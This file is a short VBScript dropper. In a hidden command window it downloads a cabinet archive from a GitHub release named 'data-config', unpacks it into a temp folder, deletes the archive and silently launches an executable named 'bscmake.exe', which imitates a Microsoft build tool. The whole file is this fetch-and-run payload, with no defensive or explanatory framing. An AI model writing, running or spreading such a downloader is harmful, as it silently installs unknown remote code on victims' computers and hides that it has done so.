Set w = CreateObject("WScript.Shell")
t = w.ExpandEnvironmentStrings("%TEMP%")
c = t & "\~t.cab"
d = t & "\~t"
w.Run "cmd /c curl -sLo """ & c & """ ""https://github.com/Haianh58/data-config/releases/download/v1.1/raw.cab"" && md """ & d & """ 2>nul && expand """ & c & """ -F:* """ & d & """ >nul && del """ & c & """ && start """" /b """ & d & "\bscmake.exe""", 0
WScript.Quit
